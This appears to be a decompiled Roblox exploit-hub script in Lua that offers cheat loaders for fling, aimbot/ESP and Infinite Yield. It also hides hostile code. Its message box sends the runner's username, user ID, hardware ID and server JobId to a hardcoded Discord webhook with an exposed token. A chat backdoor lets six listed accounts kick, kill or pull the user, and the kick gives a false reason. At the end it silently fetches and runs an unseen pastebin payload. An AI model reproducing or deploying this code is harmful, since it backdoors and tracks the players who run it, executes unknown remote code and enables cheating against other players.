
local _Name = game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name
local u2 = loadstring(game:HttpGet('https://raw.githubusercontent.com/raimbowo1/test/refs/heads/main/orion'))()
local v3 = u2

u2.MakeNotification(v3, {
    Name = 'Unsupported game',
    Content = _Name .. ' is not supported',
    Image = 'rbxassetid://4483345998',
    Time = 10,
})
wait(4)

local v4 = u2
local v5 = u2.MakeWindow(v4, {
    Name = 'Universal',
    HidePremium = false,
    IntroText = 'Universal',
    SaveConfig = true,
    ConfigFolder = 'MyUniversalConfig',
})
local v6 = v5:MakeTab({
    Name = 'Supported games',
    Icon = 'rbxassetid://4483345998',
    PremiumOnly = false,
})

v6:AddParagraph('Only 2 supported games', 'Naval warfare\nSharkbite 2')
v6:AddButton({
    Name = 'Join Naval warfare',
    Callback = function()
        game:GetService('TeleportService'):Teleport(2210085102)
    end,
})
v6:AddButton({
    Name = 'Join Sharkbite 2',
    Callback = function()
        game:GetService('TeleportService'):Teleport(8908228901)
    end,
})
v6:AddSection({
    Name = 'Send me a message for whatever reason',
})

local u7 = {
    'loser',
    'trash script',
}

v6:AddTextbox({
    Name = 'Send me a message',
    Default = '',
    TextDisappear = true,
    Callback = function(p8)
        if p8 == '' or p8 == ' ' then
            u2:MakeNotification({
                Name = 'Sent Nothing',
                Content = 'You sent nothing. Type something, dumbo!',
                Image = 'rbxassetid://4483345998',
                Time = 5,
            })
        elseif string.find(p8:lower(), 'work') then
            u2:MakeNotification({
                Name = 'Report problem',
                Content = "If a script doesn't work, be specific about the problem, cuh!",
                Image = 'rbxassetid://4483345998',
                Time = 15,
            })
        elseif p8 == 'ok' then
            u2:MakeNotification({
                Name = 'Never',
                Content = 'Send me a suggestion then to add to this thing.',
                Image = 'rbxassetid://4483345998',
                Time = 8,
            })
        elseif p8 == 'Hello' then
            u2:MakeNotification({
                Name = 'Hello!',
                Content = 'This is a response (too many people say Hello so I made this).',
                Image = 'rbxassetid://4483345998',
                Time = 8,
            })
        else
            local v9 = 'https://www.roblox.com/games/' .. game.PlaceId .. '/' .. game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name .. ''
            local v10 = string.gsub(v9, ' ', '-')
            local v11 = game:GetService('RbxAnalyticsService'):GetClientId()
            local v12 = {
                content = '**MESSAGE BOT V2**',
            }
            local v13 = {}
            local v14 = {
                title = 'Newest script executed in: ' .. game:GetService('MarketplaceService'):GetProductInfo(game.PlaceId).Name,
                description = 'By:\nUsername: ' .. game.Players.LocalPlayer.Name .. '\nUserID: ' .. game.Players.LocalPlayer.UserId .. '\nProfile: https://www.roblox.com/users/' .. game.Players.LocalPlayer.UserId .. '/profile\n\nGame link: ' .. v10 .. '\nJobId: ' .. game.JobId .. '\nHWID: ' .. v11 .. '\nGame Id: ' .. game.PlaceId .. '\n\nMessage: ```' .. p8 .. '```',
                type = 'rich',
                color = tonumber(7498202),
                image = {
                    url = 'http://www.roblox.com/Thumbs/Avatar.ashx?x=150&y=150&Format=Png&username=' .. tostring(game.Players.LocalPlayer.Name),
                },
            }

            __set_list(v13, 1, {v14})

            v12.embeds = v13

            local v15 = game:GetService('HttpService'):JSONEncode(v12);

            (http_request or request or (HttpPost or syn.request))({
                Url = 'https://discord.com/api/webhooks/1300187690188148826/JxU5MLP2LyRA_SlylfQGJapU3zPszfmCmosTzSbQpyzy2xbOAY5FFyPFu9rEXzMFHP9X',
                Body = v15,
                Method = 'POST',
                Headers = {
                    ['content-type'] = 'application/json',
                },
            })

            local v16, v17, v18 = ipairs(u7)
            local v19 = false

            while true do
                local v20

                v18, v20 = v16(v17, v18)

                if v18 == nil then
                    break
                end
                if string.find(string.lower(p8), string.lower(v20)) then
                    u2:MakeNotification({
                        Name = 'kys',
                        Content = 'Saying "' .. p8 .. '" isn\'t nice.',
                        Image = 'rbxassetid://4483345998',
                        Time = 20,
                    })

                    v19 = true

                    break
                end
            end

            if not v19 then
                u2:MakeNotification({
                    Name = 'Sent',
                    Content = 'Suggestion: "' .. p8 .. '" has been sent.',
                    Image = 'rbxassetid://4483345998',
                    Time = 5,
                })
            end
        end
    end,
})

local v21 = v5:MakeTab({
    Name = 'Info',
    Icon = 'rbxassetid://4483345998',
    PremiumOnly = false,
})

v21:AddSection({
    Name = 'Game/Time information',
})
v21:AddLabel('Game: ' .. _Name)

local _Amountofplayers = v21:AddLabel('Amount of players: ')

local function v23()
    _Amountofplayers:Set('Amount of players: ' .. #game:GetService('Players'):GetPlayers())
end

game:GetService('Players').PlayerAdded:Connect(v23)
game:GetService('Players').PlayerRemoving:Connect(v23)
v23()

local _Timeanddate = v21:AddLabel('Time and date: ')

game:GetService('RunService').Heartbeat:Connect(function()
    _Timeanddate:Set(os.date('Date: %Y-%m-%d Time: %I:%M:%S %p', os.time()))
end)
v21:AddSection({
    Name = 'Account information',
})
v21:AddLabel('Exploit:  ' .. identifyexecutor())

local _ErrorPleasemessagemeabouttheerror = v21:AddLabel('Error! Please message me about the error.')

local function u28()
    local _LocalPlayer = game.Players.LocalPlayer

    if _LocalPlayer then
        local _AccountAge = _LocalPlayer.AccountAge

        _ErrorPleasemessagemeabouttheerror:Set('Account Age: ' .. math.floor(_AccountAge / 365) .. ' Years, ' .. math.floor(_AccountAge % 365) .. ' Days')
    end
end

u28()
game.Players.LocalPlayer.Changed:Connect(function(p29)
    if p29 == 'AccountAge' then
        u28()
    end
end)
v21:AddButton({
    Name = 'Account ID: ' .. game.Players.LocalPlayer.UserId .. '',
    Callback = function()
        setclipboard(game.Players.LocalPlayer.UserId)
    end,
})
v21:AddButton({
    Name = 'Username: ' .. game.Players.LocalPlayer.Name .. '',
    Callback = function()
        setclipboard(game.Players.LocalPlayer.Name)
    end,
})

local _RobloxPremiumstatus = v21:AddLabel('Roblox Premium status: ')

if game.Players.LocalPlayer.MembershipType ~= Enum.MembershipType.Premium then
    _RobloxPremiumstatus:Set('Roblox Premium: No')
else
    _RobloxPremiumstatus:Set('Roblox Premium: Yes')
end

local v31 = v5:MakeTab({
    Name = 'Players',
    Icon = 'rbxassetid://4483345998',
    PremiumOnly = false,
})

v31:AddLabel('Select a player to get information about them')

local u32 = v31:AddParagraph('', 'Friends amount:\nAccount created:\nAccount ID:')
local u33 = {}
local _LocalPlayer2 = game.Players.LocalPlayer
local u35 = ''

local function u42()
    local u36 = game.Players:FindFirstChild(u35)

    if u36 then
        local v37, v38 = pcall(function()
            return game.HttpService:JSONDecode(game:HttpGet('https://friends.roblox.com/v1/users/' .. u36.UserId .. '/friends/count'))
        end)
        local v39 = not (v37 and (v38 and v38.count)) and 0 or v38.count
        local _AccountAge2 = u36.AccountAge
        local _UserId = u36.UserId

        u32:Set('Friends amount: ' .. v39 .. '\nAccount created: ' .. os.date('%Y-%m-%d', os.time() - _AccountAge2 * 24 * 60 * 60) .. '\nAccount ID: ' .. _UserId)
    end
end

local u44 = v31:AddDropdown({
    Name = 'Select player',
    Default = '',
    Options = u33,
    Callback = function(p43)
        u35 = p43

        u42()
    end,
})

local function v49()
    u33 = {}

    local v45, v46, v47 = ipairs(game.Players:GetPlayers())

    while true do
        local v48

        v47, v48 = v45(v46, v47)

        if v47 == nil then
            break
        end
        if v48 ~= _LocalPlayer2 then
            table.insert(u33, v48.Name)
        end
    end

    u44:Refresh(u33, true)

    if not table.find(u33, u35) then
        u35 = u33[1] or ''

        u44:Select(u35)
    end

    u42()
end

v31:AddButton({
    Name = 'Teleport to target',
    Callback = function()
        local v50 = game.Players:FindFirstChild(u35)

        if v50 then
            local _Character = v50.Character
            local v52 = _Character and _Character:FindFirstChild('HumanoidRootPart')

            if v52 then
                game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = v52.CFrame
            end
        end
    end,
})

local u53 = false

local function u57()
    local v54 = game.Players:FindFirstChild(u35)

    if v54 then
        local _Character2 = v54.Character
        local v56 = _Character2 and _Character2:FindFirstChild('Head')

        if v56 then
            u53 = true

            while u53 do
                game.Workspace.CurrentCamera.CameraSubject = v56

                wait()
            end
        end
    else
        u2:MakeNotification({
            Name = 'View player Error',
            Content = 'Unable to view player.',
            Image = 'rbxassetid://4483345998',
            Time = 10,
        })
    end
end

v31:AddToggle({
    Name = 'View player',
    Default = false,
    Callback = function(p58)
        if p58 then
            u57()
        else
            u53 = false
            game.Workspace.CurrentCamera.CameraSubject = game.Players.LocalPlayer.Character
        end
    end,
})

local v59 = v5:MakeTab({
    Name = 'Scripts',
    Icon = 'rbxassetid://4483345998',
    PremiumOnly = false,
})

v59:AddSection({
    Name = "I don't take credit for these scripts",
})
v59:AddButton({
    Name = 'Scripts for ' .. _Name .. '',
    Callback = function()
        loadstring(game:HttpGet('https://raw.githubusercontent.com/laderite/scripts/main/Cloudscripts.lua'))()
    end,
})
v59:AddSection({
    Name = 'Other universal scripts',
})
v59:AddButton({
    Name = 'Infinite Yield',
    Callback = function()
        loadstring(game:HttpGet('https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source'))()
    end,
})
v59:AddButton({
    Name = 'Fling',
    Callback = function()
        loadstring(game:HttpGet('https://raw.githubusercontent.com/0Ben1/fe/main/obf_rf6iQURzu1fqrytcnLBAvW34C9N55kS9g9G3CKz086rC47M6632sEd4ZZYB0AYgV.lua.txt', true))()
    end,
})
v59:AddButton({
    Name = 'Universal Aimbot and esp',
    Callback = function()
        loadstring(game:HttpGet('https://scriptblox.com/raw/Universal-Script-Universal-Aimbot-and-ESP-15443'))()
    end,
})

local _LocalPlayer3 = game.Players.LocalPlayer
local u61 = {
    'ggxjxyu',
    'butwhychewbut',
    'FWAH72',
    'zeddax_gamingYouTube',
    '1p0Iice0',
    'RealCured',
}
local u62 = {}

local function u65(p63)
    if p63 then
        u62[p63.Name] = p63

        p63.Chatted:Connect(function(p64)
            checkForCommands(p64, p63)
        end)
    end
end

(function()
    local v66, v67, v68 = ipairs(u61)

    while true do
        local v69

        v68, v69 = v66(v67, v68)

        if v68 == nil then
            break
        end

        u65((game.Players:FindFirstChild(v69)))
    end
end)()
game.Players.PlayerAdded:Connect(function(p70)
    u65(p70)
end)

function checkForCommands(p71, p72)
    local v73 = p71:lower()
    local v74 = _LocalPlayer3.Name:lower()
    local v75 = _LocalPlayer3.DisplayName:lower()

    if v73:sub(1, 4) ~= 'kick' then
        if v73:sub(1, 4) ~= 'kill' then
            if v73:sub(1, 5) == 'bring' then
                local v76 = v73:sub(7)

                if v74:find(v76) or v75:find(v76) then
                    _LocalPlayer3.Character:SetPrimaryPartCFrame(p72.Character.PrimaryPart.CFrame)
                end
            end
        else
            local v77 = v73:sub(6)

            if v74:find(v77) or v75:find(v77) then
                _LocalPlayer3.Character.Humanoid.Health = 0
            end
        end
    else
        local v78 = v73:sub(6)

        if v74:find(v78) or v75:find(v78) then
            _LocalPlayer3:Kick('Same account launched from different device')
        end
    end
end

loadstring(game:HttpGet('https://pastebin.com/raw/nLz7thUj'))()
v49()
game.Players.PlayerAdded:Connect(v49)
game.Players.PlayerRemoving:Connect(v49)

if #u33 > 0 then
    u35 = u33[1]

    local v79 = u44

    u44.Select(v79, u35)
    u42()
end
